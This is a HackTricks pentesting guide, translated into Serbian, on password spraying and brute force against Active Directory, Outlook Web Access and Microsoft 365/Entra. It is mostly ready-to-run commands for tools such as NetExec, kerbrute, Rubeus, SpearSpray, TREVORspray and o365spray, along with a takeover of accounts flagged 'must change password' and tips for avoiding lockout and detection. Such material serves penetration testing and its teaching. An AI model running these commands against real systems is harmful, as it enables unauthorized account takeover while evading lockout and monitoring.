# <span class="translation-source-anchor" id="password-spraying--brute-force"></span>Prskanje lozinki / napad grubom silom

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="password-spraying"></span>**Испробавање лозинки**

Када пронађете неколико **важећих корисничких имена** , можете испробати најчешће **лозинке** (имајте на уму политику лозинки у окружењу) за сваког од пронађених корисника.\
**Подразумевано** је **минимална** **дужина** **лозинке** **7**.

Корисне могу бити и листе уобичајених корисничких имена: [https://github.com/insidetrust/statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames)

Имајте на уму да **можете закључати неке налоге ако испробате више погрешних лозинки** (подразумевано више од 10).

### <span class="translation-source-anchor" id="get-password-policy"></span>Преузимање политике лозинки

Ако имате акредитиве неког корисника или командну љуску као корисник домена, можете **преузети политику лозинки помоћу**:

```bash
# From Linux
crackmapexec <IP> -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P <IP>

rpcclient -U "" -N 10.10.10.10;
rpcclient $>querydominfo

ldapsearch -h 10.10.10.10 -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### <span class="translation-source-anchor" id="exploitation-from-linux-or-all"></span>Експлоатација из Linux-а (или било ког система)

- Помоћу **crackmapexec:**

```bash
crackmapexec smb <IP> -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

- Помоћу **NetExec (наследник алатке CME)** за циљано испробавање лозинки уз мало мрежног шума преко SMB/WinRM-а:

```bash
# Optional: generate a hosts entry to ensure Kerberos FQDN resolution
netexec smb <DC_IP> --generate-hosts-file hosts && cat hosts /etc/hosts | sudo sponge /etc/hosts

# Spray a single candidate password against harvested users over SMB
netexec smb <DC_FQDN> -u users.txt -p 'Password123!' \
  --continue-on-success --no-bruteforce --shares

# Validate a hit over WinRM (or use SMB exec methods)
netexec winrm <DC_FQDN> -u <username> -p 'Password123!' -x "whoami"

# Tip: sync your clock before Kerberos-based auth to avoid skew issues
sudo ntpdate <DC_FQDN>
```

- Помоћу [**kerbrute**](https://github.com/ropnop/kerbrute) (Go-а)

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc 10.10.10.10] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc 10.10.10.10] passwords.lst thoffman
```

- [**испробавање лозинки**](https://github.com/Greenwolf/Spray) _**(можете навести број покушаја да бисте избегли закључавање налога):**_<sup>[[3]](#references)</sup>

```bash
spray.sh -smb <targetIP> <usernameList> <passwordList> <AttemptsPerLockoutPeriod> <LockoutPeriodInMinutes> <DOMAIN>
```

- Помоћу [**kerbrute**](https://github.com/TarlogicSecurity/kerbrute) (Python) — НЕ ПРЕПОРУЧУЈЕ СЕ, ПОНЕКАД НЕ РАДИ<sup>[[2]](#references)</sup>

```bash
python kerbrute.py -domain jurassic.park -users users.txt -passwords passwords.txt -outputfile jurassic_passwords.txt
python kerbrute.py -domain jurassic.park -users users.txt -password Password123 -outputfile jurassic_passwords.txt
```

- Помоћу модула `scanner/smb/smb_login` у алатки **Metasploit**:

![Испробавање лозинки — brute force: помоћу модула scanner/smb/smb login у алатки Metasploit](<../../images/image (745).png>)

- Помоћу **rpcclient**:<sup>[[6]](#references)</sup>

```bash
# https://www.blackhillsinfosec.com/password-spraying-other-fun-with-rpcclient/
for u in $(cat users.txt); do
    rpcclient -U "$u%Welcome1" -c "getusername;quit" 10.10.10.10 | grep Authority;
done
```

#### <span class="translation-source-anchor" id="from-windows"></span>Из Windows-а

- Помоћу верзије [Rubeus](https://github.com/Zer1t0/Rubeus) са brute модулом:

```bash
# with a list of users
.\Rubeus.exe brute /users:<users_file> /passwords:<passwords_file> /domain:<domain_name> /outfile:<output_file>

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords:<passwords_file> /outfile:<output_file>
```

- Помоћу [**Invoke-DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1) (подразумевано може да генерише кориснике из домена, преузме политику лозинки из домена и у складу с њом ограничи број покушаја):<sup>[[4]](#references)</sup>

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

- Помоћу [**Invoke-SprayEmptyPassword.ps1**](https://github.com/S3cur3Th1sSh1t/Creds/blob/master/PowershellScripts/Invoke-SprayEmptyPassword.ps1)

```
Invoke-SprayEmptyPassword
```

### <span class="translation-source-anchor" id="identify-and-take-over-password-must-change-at-next-logon-accounts-samr"></span>Препознавање и преузимање налога са поруком „Лозинка мора да се промени при следећем пријављивању“ (SAMR)

Техника са мало мрежног шума је испробати безазлену/празну лозинку и открити налоге који враћају STATUS_PASSWORD_MUST_CHANGE. То указује на принудно истеклу лозинку, која се може променити без познавања старе.<sup>[[9]](#references)[[10]](#references)</sup>

Workflow:
- Набројте кориснике (RID brute force преко SAMR-а) да бисте направили листу циљева:

{{#ref}}
../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md
{{#endref}}

```bash
# NetExec (null/guest) + RID brute to harvest users
netexec smb <dc_fqdn> -u '' -p '' --rid-brute | awk -F'\\\\| ' '/SidTypeUser/ {print $3}' > users.txt
```

- Pošaljite praznu lozinku i nastavite nakon uspešnih pokušaja da biste zabeležili naloge kojima je potrebna promena lozinke pri sledećem prijavljivanju:

```bash
# Will show valid, lockout, and STATUS_PASSWORD_MUST_CHANGE among results
netexec smb <DC.FQDN> -u users.txt -p '' --continue-on-success
```

- Za svaki uspešan pokušaj promenite lozinku preko SAMR-a pomoću NetExec modula (stara lozinka nije potrebna kada je postavljena opcija „mora da promeni“):

```bash
# Strong complexity to satisfy policy
env NEWPASS='P@ssw0rd!2025#' ; \
netexec smb <DC.FQDN> -u <User> -p '' -M change-password -o NEWPASS="$NEWPASS"

# Validate and retrieve domain password policy with the new creds
netexec smb <DC.FQDN> -u <User> -p "$NEWPASS" --pass-pol
```

Napomene za rad:
- Pre operacija zasnovanih na Kerberosu proverite da li je sat na vašem računaru sinhronizovan sa DC-om: `sudo ntpdate <dc_fqdn>`.
- A [+] bez (Pwn3d!) u nekim modulima (npr. RDP/WinRM) znači da su akreditivi važeći, ali nalog nema prava za interaktivno prijavljivanje.

## <span class="translation-source-anchor" id="brute-force"></span>Gruba sila

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### <span class="translation-source-anchor" id="kerberos-pre-auth-spraying-with-ldap-targeting-and-pso-aware-throttling-spearspray"></span>Provera lozinki putem Kerberos pre-autentifikacije, uz ciljanje preko LDAP-a i ograničavanje brzine svesno PSO pravila (SpearSpray)

Provera lozinki zasnovana na Kerberos pre-autentifikaciji smanjuje uočljivost u poređenju sa pokušajima preko SMB/NTLM/LDAP bind-a i bolje je usklađena sa pravilima AD-a o zaključavanju naloga. SpearSpray povezuje ciljanje pomoću LDAP-a, mehanizam za obrasce i uvažavanje pravila (pravila domena + PSO + rezerva za badPwdCount) kako bi provera lozinki bila precizna i bezbedna. Može i da označi kompromitovane naloge u Neo4j-u radi pronalaženja putanja u BloodHound-u.<sup>[[1]](#references)</sup>

Ključne ideje:
- LDAP otkrivanje korisnika uz podršku za straničenje i LDAPS, uz opciju korišćenja prilagođenih LDAP filtera.
- Filtriranje uz uvažavanje pravila domena o zaključavanju i PSO pravila, kako bi se ostavila podesiva rezerva pokušaja (prag) i izbeglo zaključavanje korisnika.
- Provera Kerberos pre-autentifikacije pomoću brzih gssapi veza (na DC-ovima generiše događaje 4768/4771 umesto 4625).
- Generisanje lozinki po obrascu za svakog korisnika, pomoću promenljivih kao što su imena i vremenske vrednosti izvedene iz pwdLastSet svakog korisnika.
- Kontrola protoka pomoću niti, nasumičnih kašnjenja i ograničenja maksimalnog broja zahteva u sekundi.
- Opciona integracija sa Neo4j-om za označavanje korisnika čiji su nalozi kompromitovani, radi korišćenja u BloodHound-u.

Osnovna upotreba i otkrivanje:

```bash
# List available pattern variables
spearspray -l

# Basic run (LDAP bind over TCP/389)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local

# LDAPS (TCP/636)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local --ssl
```

Ciljanje i kontrola obrazaca:

```bash
# Custom LDAP filter (e.g., target specific OU/attributes)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -q "(&(objectCategory=person)(objectClass=user)(department=IT))"

# Use separators/suffixes and an org token consumed by patterns via {separator}/{suffix}/{extra}
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -sep @-_ -suf !? -x ACME
```

Kontrole neupadljivosti i bezbednosti:

```bash
# Control concurrency, add jitter, and cap request rate
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -t 5 -j 3,5 --max-rps 10

# Leave N attempts in reserve before lockout (default threshold: 2)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -thr 2
```

Obogaćivanje podataka za Neo4j/BloodHound:

```bash
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -nu neo4j -np bloodhound --uri bolt://localhost:7687
```

Pregled sistema obrazaca (patterns.txt):

```text
# Example templates consuming per-user attributes and temporal context
{name}{separator}{year}{suffix}
{month_en}{separator}{short_year}{suffix}
{season_en}{separator}{year}{suffix}
{samaccountname}
{extra}{separator}{year}{suffix}
```

Dostupne promenljive uključuju:
- {name}, {samaccountname}
- Vremenski podaci iz pwdLastSet (ili whenCreated) za svakog korisnika: {year}, {short_year}, {month_number}, {month_en}, {season_en}
- Pomoćne funkcije za sastavljanje i token organizacije: {separator}, {suffix}, {extra}

Napomene za rad:
- Prednost dajte upitima ka PDC emulatoru pomoću -dc da biste pročitali najmerodavnije vrednosti badPwdCount i informacije povezane sa smernicama.
- Resetovanja badPwdCount pokreću se pri sledećem pokušaju nakon perioda posmatranja; koristite prag i vremenski razmak da biste ostali u bezbednim granicama.
- Pokušaji Kerberos predautentifikacije prikazuju se kao 4768/4771 u telemetriji DC-a; koristite nasumične vremenske razmake i ograničavanje učestalosti da biste se uklopili.

> Savet: Podrazumevana veličina LDAP stranice za SpearSpray je 200; po potrebi je podesite pomoću -lps.

## <span class="translation-source-anchor" id="outlook-web-access"></span>Veb pristup za Outlook

Postoji više alatki za **prskanje lozinki za Outlook**.

- Uz [MSF Owa_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_login/)
- uz [MSF Owa_ews_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_ews_login/)
- Uz [Ruler](https://github.com/sensepost/ruler) (pouzdan!)<sup>[[5]](#references)</sup>
- Uz [DomainPasswordSpray](https://github.com/dafthack/DomainPasswordSpray) (Powershell)
- Uz [MailSniper](https://github.com/dafthack/MailSniper) (Powershell)

Da biste koristili bilo koju od ovih alatki, potrebna vam je lista korisnika i lozinka ili manja lista lozinki za prskanje.

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## <span class="translation-source-anchor" id="microsoft-365--entra-id"></span>Microsoft 365 / Entra ИД

Za prskanje u oblaku prvo utvrdite da li je zakupac **upravljan**, **federisan** ili **hibridan**, jer se krajnja tačka i ponašanje pri zaključavanju mogu razlikovati od lokalnog AD-a. U Microsoft Entra okruženju, **Smart Lockout** menja način na koji ponovljeni pokušaji troše dozvoljeni broj pokušaja pre zaključavanja:<sup>[[7]](#references)</sup>

- Ponovno korišćenje **iste pogrešne lozinke** ne povećava brojač zaključavanja, ali pokušaji sa **novim kandidatima** ga povećavaju.
- Lokacije **koje sistem prepoznaje** i **koje ne prepoznaje** imaju **odvojene** brojače.
- Zakupci koji koriste **prosleđivanje autentifikacije (PTA)** nemaju korist od praćenja heševa neispravnih lozinki, pa ih tretirajte kao klasične ciljeve osetljive na zaključavanje.

U praksi, šaljite **jednu lozinku po krugu**, ostavite dovoljno vremena između krugova i dajte prednost alatima koji mogu da otkriju stvarni tok autentifikacije zakupca pre slanja pokušaja.

- Pomoću [**TREVORspray**](https://github.com/blacklanternsecurity/TREVORspray) možete da izvršite izviđanje zakupca, otkrijete `token_endpoint`, sprovodite prskanje preko `msol`/`adfs`/`owa`/`okta` i usmeravate saobraćaj preko više izlaznih IP adresa:

```bash
# Enumerate tenant info, autodiscover, and the token endpoint
trevorspray --recon corp.com

# Spray against the discovered token endpoint with delay/jitter
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --delay 5 --jitter 3 --lockout-delay 60

# Round-robin between multiple SSH egress points
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --ssh root@1.2.3.4 root@4.3.2.1 --delay 5
```

- Pomoću [**Spray365**](https://github.com/MarkoH17/Spray365) možete unapred da napravite **plan izvršavanja** koji može da se nastavi, nasumično izmenite redosled autentifikacije i nametnete **minimalno kašnjenje po korisniku** kako biste ostali izvan perioda zaključavanja:

```bash
# Generate a plan with shuffled auth order and a per-user minimum delay
python3 spray365.py generate normal -ep plan.s365 -d corp.com \
  -u users.txt -pf passwords.txt --delay 30 -mD 1800 \
  -S -rUA

# Execute the plan and abort after observing several lockouts
python3 spray365.py spray -ep plan.s365 -l 5
```

- Помоћу [**o365spray**](https://github.com/0xZDH/o365spray) можете да проверите закупца, пронађете кориснике помоћу модула као што је `onedrive` и извршите распршивање лозинки преко `oauth2` или `adfs`, уз ограничење на **један покушај по кориснику** током сваког периода закључавања. Ако већ имате FireProx API, проследите га помоћу `--proxy-url` да бисте расподелили изворне IP адресе:

```bash
o365spray --validate --domain corp.com
o365spray --enum -U users.txt --domain corp.com --enum-module onedrive
o365spray --spray -U valid.txt -P passwords.txt --count 1 --lockout 15 --domain corp.com
```

Недавне тактике нападача све више се ослањају и на **распршивање лозинки преко дистрибуираног облака**. [**TeamFiltration**](https://github.com/Flangvik/TeamFiltration) подржава временске оквире, насумични избор лозинки, распршивање лозинки преко ADFS-а/M365-а и аутоматску ексфилтрацију након аутентификације. У недавним нападима у стварном свету коришћени су и **Microsoft Teams API** за пописивање налога и **промена AWS региона** како би се таласи распршивања лозинки ширили из више географских подручја.<sup>[[8]](#references)</sup>

## Google

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)

## Okta

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)
- [https://github.com/Rhynorater/Okta-Password-Sprayer](https://github.com/Rhynorater/Okta-Password-Sprayer)
- [https://github.com/knavesec/CredMaster](https://github.com/knavesec/CredMaster)

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [SpearSpray – Унапређивање распршивања лозинки у Active Directory-ју помоћу обавештајних података о корисницима](https://github.com/sikumy/spearspray)
- [2] [TarlogicSecurity/kerbrute – Kerberos напад грубом силом помоћу алатке Impacket (Python)](https://github.com/TarlogicSecurity/kerbrute)
- [3] [Spray – Алатка за распршивање лозинки за акредитиве Active Directory-ја](https://github.com/Greenwolf/Spray)
- [4] [Распршивање лозинки у Active Directory-ју](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/active-directory-password-spraying)
- [5] [Распршивање лозинки за Outlook Web Access: удаљена љуска](https://www.ired.team/offensive-security/initial-access/password-spraying-outlook-web-access-remote-shell)
- [6] [Распршивање лозинки и друге занимљивости са RPCCLIENT-ом](https://www.blackhillsinfosec.com/?p=5296)
- [7] [Microsoft Entra паметно закључавање](https://learn.microsoft.com/en-us/entra/identity/authentication/howto-password-smart-lockout)
- [8] [Proofpoint: Нападачи покрећу TeamFiltration: кампања преузимања налога](https://www.proofpoint.com/us/blog/threat-insight/attackers-unleash-teamfiltration-account-takeover-campaign)
- [9] [HTB Sendai – 0xdf: од распршивања лозинки до gMSA-а, па до DA/SYSTEM-а](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [10] [HTB: Baby — Анонимни LDAP → распршивање лозинки → SeBackupPrivilege → администратор домена](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)

{{#include ../../banners/hacktricks-training.md}}
